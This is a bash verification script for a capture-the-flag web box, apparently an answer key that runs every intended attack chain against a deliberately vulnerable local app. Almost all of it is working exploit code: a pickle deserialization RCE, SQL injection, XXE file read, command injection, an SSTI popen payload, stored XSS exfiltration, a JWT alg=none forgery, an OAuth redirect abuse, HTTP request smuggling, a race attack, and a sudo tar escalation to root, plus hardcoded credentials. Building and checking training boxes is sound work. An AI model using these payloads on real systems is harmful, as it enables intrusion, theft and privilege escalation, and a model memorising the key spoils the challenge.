#!/usr/bin/env bash
# verify.sh — proves all 10 flags are reachable, run from the host but
# exercising the guest's own loopback (via SSH) for every step.
set -euo pipefail
cd "$(dirname "$0")/.."

KEY="keys/ctfbuilder_ed25519"
PORT=2216
HOST="ctfbuilder@127.0.0.1"
SSH_OPTS=(-i "$KEY" -p "$PORT" -o StrictHostKeyChecking=accept-new -o UserKnownHostsFile=/dev/null -o ConnectTimeout=10)
RELEASE_SECRET=$(cat ../organizer/release-secret.txt)
SVC_PASSWORD="Overhaul2026!"
ADMIN_TOKEN="identity-overhaul-admin-review-9f12"
INTERNAL_TOKEN="platform-ctrl-plane-identity-bf04"

SSH() { ssh "${SSH_OPTS[@]}" "$HOST" "$@"; }
SCP() { scp -i "$KEY" -P "$PORT" -o StrictHostKeyChecking=accept-new -o UserKnownHostsFile=/dev/null "$@"; }

check() {
    local n="$1" got="$2"
    local want
    want=$(python3 -c "
import hmac, hashlib
d = hmac.new('$RELEASE_SECRET'.encode(), f'palimpsest-veteran-identityoverhaul:$n'.encode(), hashlib.sha256).hexdigest()
print(f'HLC{{{d[:10]}}}')")
    if [ "$got" = "$want" ]; then
        echo "flag $n: OK ($got)"
    else
        echo "flag $n: MISMATCH got='$got' want='$want'" >&2
        exit 1
    fi
}

echo "== Flag 1 (primary): info disclosure (archive draft) + IDOR + CORS misconfig + SSRF (/api/account/2 -> webhook -> internal control-plane) =="
HINT=$(SSH "curl -s http://localhost:5000/archive/identity_overhaul_notes_draft.txt")
echo "$HINT" | grep -q "account id 2" || { echo "info-disclosure hint missing expected content" >&2; exit 1; }
CORS_HEADERS=$(SSH "curl -s -D - -o /dev/null -H 'Origin: https://evil-flag1.example' http://localhost:5000/api/account/2")
echo "$CORS_HEADERS" | grep -qi 'access-control-allow-origin: https://evil-flag1.example' || { echo "Origin not reflected -- CORS bug not present as designed!" >&2; exit 1; }
echo "$CORS_HEADERS" | grep -qi 'access-control-allow-credentials: true' || { echo "Credentials not allowed -- CORS bug not present as designed!" >&2; exit 1; }
ACCOUNT_BODY=$(SSH "curl -s -H 'Origin: https://evil-flag1.example' http://localhost:5000/api/account/2")
echo "$ACCOUNT_BODY" | grep -q "$INTERNAL_TOKEN" || { echo "internal token not leaked via IDOR -- chain not present as designed!" >&2; exit 1; }
F1=$(SSH "curl -s -X POST http://localhost:5000/webhooks/verify -H 'Content-Type: application/json' -d '{\"url\":\"http://127.0.0.1:8600/internal/platform-status?auth=$INTERNAL_TOKEN\"}'" | grep -oE 'HLC\{[a-f0-9]{10}\}')
check 1 "$F1"

echo "== Flag 1 (alt route): insecure deserialization -- unrestricted pickle.loads() in 'restore my saved identity profile', same flag =="
PROFILE_JSON=$(mktemp)
python3 -c "
import pickle, base64, subprocess, json
class Exploit:
    def __reduce__(self):
        return (subprocess.check_output, (['cat', '/app/data/.overhaul/identity_restore_secret.txt'],))
blob = base64.b64encode(pickle.dumps(Exploit())).decode()
print(json.dumps({'profile_blob': blob}))
" > "$PROFILE_JSON"
SCP "$PROFILE_JSON" "$HOST:/tmp/profile_blob.json"
F1_ALT=$(SSH "curl -s -X POST http://localhost:5000/identity/profile/restore -H 'Content-Type: application/json' --data @/tmp/profile_blob.json" | grep -oE 'HLC\{[a-f0-9]{10}\}')
rm -f "$PROFILE_JSON"
[ "$F1_ALT" = "$F1" ] || { echo "insecure-deserialization alt route produced a different value than the primary SSRF route!" >&2; exit 1; }
echo "flag 1 alt route (insecure deserialization): OK, matches ($F1_ALT)"

echo "== Flag 2 (primary): SQLi UNION leak of a disguised-upload path -> path traversal download =="
ENCODED_PAYLOAD=$(python3 -c "import urllib.parse; print(urllib.parse.quote(\"zzz' UNION SELECT 999, path, path FROM platform_exports WHERE id=701-- \"))")
LEAKED_PATH=$(SSH "curl -s 'http://localhost:5000/search-exports?q=$ENCODED_PAYLOAD'" | grep -oE '#999 -- [^<]+' | sed 's/#999 -- //')
ENCODED_FILE=$(python3 -c "import urllib.parse,sys; print(urllib.parse.quote(sys.argv[1]))" "$LEAKED_PATH")
F2=$(SSH "curl -s 'http://localhost:5000/download?file=$ENCODED_FILE'" | grep -oE 'HLC\{[a-f0-9]{10}\}')
check 2 "$F2"

echo "== Flag 2 (alt route): XXE -- bulk catalog resync resolves a local-file external entity to the SAME flag =="
XXE_B64=$(printf '%s' '<?xml version="1.0"?>
<!DOCTYPE catalog [
  <!ENTITY xxe SYSTEM "file:///app/data/.overhaul/legacy_secrets.txt">
]>
<catalog><product><name>&xxe;</name></product></catalog>' | base64 -w0)
SSH "echo $XXE_B64 | base64 -d > /tmp/xxe_payload.xml && curl -s -F 'catalog=@/tmp/xxe_payload.xml;type=text/xml' http://localhost:5000/catalog/resync" > /tmp/xxe_resp.$$.json
F2_XXE=$(grep -oE 'HLC\{[a-f0-9]{10}\}' /tmp/xxe_resp.$$.json)
rm -f /tmp/xxe_resp.$$.json
[ "$F2_XXE" = "$F2" ] || { echo "XXE alt route produced a different value!" >&2; exit 1; }
echo "flag 2 alt route (XXE): OK, matches ($F2_XXE)"

echo "== Flag 2 (alt route): OS command injection -- unsanitized host in the supplier ping diagnostic, same flag =="
F2_CMD=$(SSH "curl -s -X POST http://localhost:5000/diagnostics/ping-supplier -H 'Content-Type: application/json' -d '{\"host\":\"127.0.0.1; cat /app/data/.overhaul/cmdinj_secret.txt\"}'" | grep -oE 'HLC\{[a-f0-9]{10}\}')
[ "$F2_CMD" = "$F2" ] || { echo "Command-injection alt route produced a different value!" >&2; exit 1; }
echo "flag 2 alt route (command injection): OK, matches ($F2_CMD)"

echo "== Flag 2 (alt route): SSTI -- unsandboxed render_template_string() in the seller email-template preview =="
SSTI_JSON=$(mktemp)
python3 -c "
import json
payload = '{{ self.__init__.__globals__.__builtins__.__import__(\"os\").popen(\"cat /app/data/.overhaul/ssti_secret.txt\").read() }}'
print(json.dumps({'template': payload}))
" > "$SSTI_JSON"
SCP "$SSTI_JSON" "$HOST:/tmp/ssti_payload.json"
F2_SSTI=$(SSH "curl -s -X POST http://localhost:5000/seller/1/email-template/preview -H 'Content-Type: application/json' --data @/tmp/ssti_payload.json" | grep -oE 'HLC\{[a-f0-9]{10}\}')
rm -f "$SSTI_JSON"
[ "$F2_SSTI" = "$F2" ] || { echo "SSTI alt route produced a different value!" >&2; exit 1; }
echo "flag 2 alt route (SSTI): OK, matches ($F2_SSTI)"

echo "== Flag 2 (alt route): Python-native prototype pollution -- unguarded recursive merge poisons a shared defaults object =="
SSH "curl -s -X POST http://localhost:5000/account/42/preferences -H 'Content-Type: application/json' -d '{\"settings\":{\"__proto__\":{\"is_admin\":true}}}'" >/dev/null
F2_PP=$(SSH "curl -s http://localhost:5000/account/918273/dashboard" | grep -oE 'HLC\{[a-f0-9]{10}\}')
[ "$F2_PP" = "$F2" ] || { echo "Prototype-pollution alt route produced a different value!" >&2; exit 1; }
echo "flag 2 alt route (prototype pollution): OK, matches ($F2_PP)"

echo "== Flag 2 (alt route): business logic -> CSRF/clickjacking-gated verify -> stored XSS -> bot exfil =="
SSH "curl -s -X POST http://localhost:5000/platform/credits-adjust -H 'Content-Type: application/json' -d '{\"seller_id\":1,\"items\":[{\"price\":10,\"qty\":1}]}'" >/dev/null
HEADERS=$(SSH "curl -sI 'http://localhost:5000/admin/verify-seller' --cookie 'admin_token=$ADMIN_TOKEN'")
if echo "$HEADERS" | grep -qi 'x-frame-options\|content-security-policy'; then
    echo "Anti-framing header present on /admin/verify-seller -- box is not vulnerable as designed!" >&2
    exit 1
fi
SSH "curl -s 'http://localhost:5000/admin/verify-seller?seller_id=1' --cookie 'admin_token=$ADMIN_TOKEN'" >/dev/null
SSH "curl -s -X POST http://localhost:5000/product/1/review --data-urlencode 'author=attacker' --data-urlencode 'body=<script>document.getElementById(\"exfil-slot\").textContent = document.getElementById(\"admin-secret\").textContent;</script>'" >/dev/null
SSH "curl -s -X POST http://localhost:5000/admin/run-review-bot --cookie 'admin_token=$ADMIN_TOKEN' --data 'product_id=1'" >/dev/null
sleep 2
F2_XSS=$(SSH "curl -s http://localhost:5000/admin/bot-result --cookie 'admin_token=$ADMIN_TOKEN'" | grep -oE 'HLC\{[a-f0-9]{10}\}')
[ "$F2_XSS" = "$F2" ] || { echo "Business-logic/CSRF/clickjacking/XSS chain produced a different value!" >&2; exit 1; }
echo "flag 2 alt route (business logic + CSRF + clickjacking + stored XSS): OK, matches ($F2_XSS)"

echo "== Flag 3: JWT 'alg=none' forgery -- a hand-rolled identity-token verifier trusts a token's own header =="
JWT_FORGED=$(python3 -c "
import base64, json
def b64url(d): return base64.urlsafe_b64encode(d).rstrip(b'=').decode()
h = b64url(json.dumps({'alg':'none','typ':'JWT'}).encode())
p = b64url(json.dumps({'role':'admin'}).encode())
print(f'{h}.{p}.')
")
F3=$(SSH "curl -s http://localhost:5000/identity/admin/panel --cookie 'identity_token=$JWT_FORGED'" | grep -oE 'HLC\{[a-f0-9]{10}\}')
check 3 "$F3"

echo "== Flag 4: OAuth redirect_uri validated only via the current request's own Host header + code not bound to client =="
OAUTH_RESP=$(SSH "curl -s -D - -o /dev/null -H 'Host: evil-attacker.example' 'http://localhost:5000/oauth/authorize?supplier_id=1&redirect_uri=http://evil-attacker.example/collect&state=xyz'")
CODE=$(echo "$OAUTH_RESP" | grep -i '^location' | grep -oE 'code=[a-f0-9]+' | cut -d= -f2)
[ -n "$CODE" ] || { echo "no oauth code issued -- Host-header redirect_uri bypass not present as designed!" >&2; exit 1; }
TOKEN_RESP=$(SSH "curl -s -X POST http://localhost:5000/oauth/token -H 'Content-Type: application/json' -d '{\"code\":\"$CODE\"}'")
ACCESS=$(echo "$TOKEN_RESP" | python3 -c "import json,sys; print(json.load(sys.stdin)['access_token'])")
F4=$(SSH "curl -s http://localhost:5000/oauth/supplier-portal -H 'Authorization: Bearer $ACCESS'" | grep -oE 'HLC\{[a-f0-9]{10}\}')
check 4 "$F4"

echo "== Flag 5: HTTP request smuggling -- genuine CL.TE desync between nginx (port 8080) and a lenient backend =="
SMUGGLE_PY=$(mktemp)
cat > "$SMUGGLE_PY" << 'PYEOF'
import socket, sys, time

smuggled_req = (
    "GET /admin-internal/promote HTTP/1.1\r\n"
    "Host: localhost\r\n"
    "X-Ignore-This: bogus\r\n"
    "\r\n"
)
chunked_body = "0\r\n\r\n" + smuggled_req
body_len = len(chunked_body.encode())
req1 = (
    "POST / HTTP/1.1\r\n"
    "Host: localhost\r\n"
    f"Content-Length: {body_len}\r\n"
    "Transfer_Encoding: chunked\r\n"
    "Connection: keep-alive\r\n"
    "\r\n"
    f"{chunked_body}"
)
s = socket.create_connection(("127.0.0.1", 8080), timeout=5)
s.sendall(req1.encode())
time.sleep(0.5)
s.close()
print("smuggle request sent")
PYEOF
SCP "$SMUGGLE_PY" "$HOST:/tmp/smuggle_poc.py"
rm -f "$SMUGGLE_PY"
SSH "curl -s -o /dev/null -w '%{http_code}' http://localhost:8080/admin-internal/promote" | grep -q '^403$' || { echo "nginx did not block /admin-internal/promote directly -- ACL not present as designed!" >&2; exit 1; }
BEFORE=$(SSH "curl -s http://localhost:8080/status")
echo "$BEFORE" | grep -q '"promoted": false' || { echo "unexpected pre-smuggling /status state: $BEFORE" >&2; exit 1; }
SSH "python3 /tmp/smuggle_poc.py"
sleep 1
F5=$(SSH "curl -s http://localhost:8080/status" | grep -oE 'HLC\{[a-f0-9]{10}\}')
check 5 "$F5"

echo "== Flag 6: race condition -- TOCTOU gap in 'redeem loyalty coupon' lets concurrent redemptions stack =="
RACE_PY=$(mktemp)
cat > "$RACE_PY" << 'PYEOF'
import concurrent.futures, json, urllib.request

def redeem(_):
    req = urllib.request.Request(
        "http://localhost:5000/loyalty/redeem",
        data=json.dumps({"user_id": 77, "coupon": "WELCOME100"}).encode(),
        headers={"Content-Type": "application/json"},
        method="POST",
    )
    try:
        with urllib.request.urlopen(req, timeout=10) as resp:
            return resp.status
    except Exception:
        return 0

with concurrent.futures.ThreadPoolExecutor(max_workers=25) as ex:
    list(ex.map(redeem, range(25)))

print(urllib.request.urlopen("http://localhost:5000/loyalty/vip-flag?user_id=77").read().decode())
PYEOF
SCP "$RACE_PY" "$HOST:/tmp/race_test.py"
rm -f "$RACE_PY"
F6=$(SSH "python3 /tmp/race_test.py" | grep -oE 'HLC\{[a-f0-9]{10}\}')
check 6 "$F6"

echo "== Flag 7-8: SSH foothold with the leaked 'sync_svc' credential =="
SSH "command -v sshpass >/dev/null 2>&1 || sudo apt-get install -y -qq sshpass >/dev/null 2>&1"
F7=$(SSH "sshpass -p '$SVC_PASSWORD' ssh -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null sync_svc@localhost cat user.txt")
check 7 "$F7"
F8=$(SSH "sshpass -p '$SVC_PASSWORD' ssh -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null sync_svc@localhost cat notes.txt" | grep -oE 'HLC\{[a-f0-9]{10}\}')
check 8 "$F8"

echo "== Flag 9: root-only log, read via the 'tar' GTFOBins escape =="
F9=$(SSH "sshpass -p '$SVC_PASSWORD' ssh -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null sync_svc@localhost 'sudo tar cf - /var/log/palimpsest_ops.log | tar xO'" | grep -oE 'HLC\{[a-f0-9]{10}\}')
check 9 "$F9"

echo "== Flag 10: root.txt via the same escape =="
F10=$(SSH "sshpass -p '$SVC_PASSWORD' ssh -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null sync_svc@localhost 'sudo tar cf - /root/root.txt | tar xO'")
check 10 "$F10"

echo
echo "All 10 flags verified end-to-end."
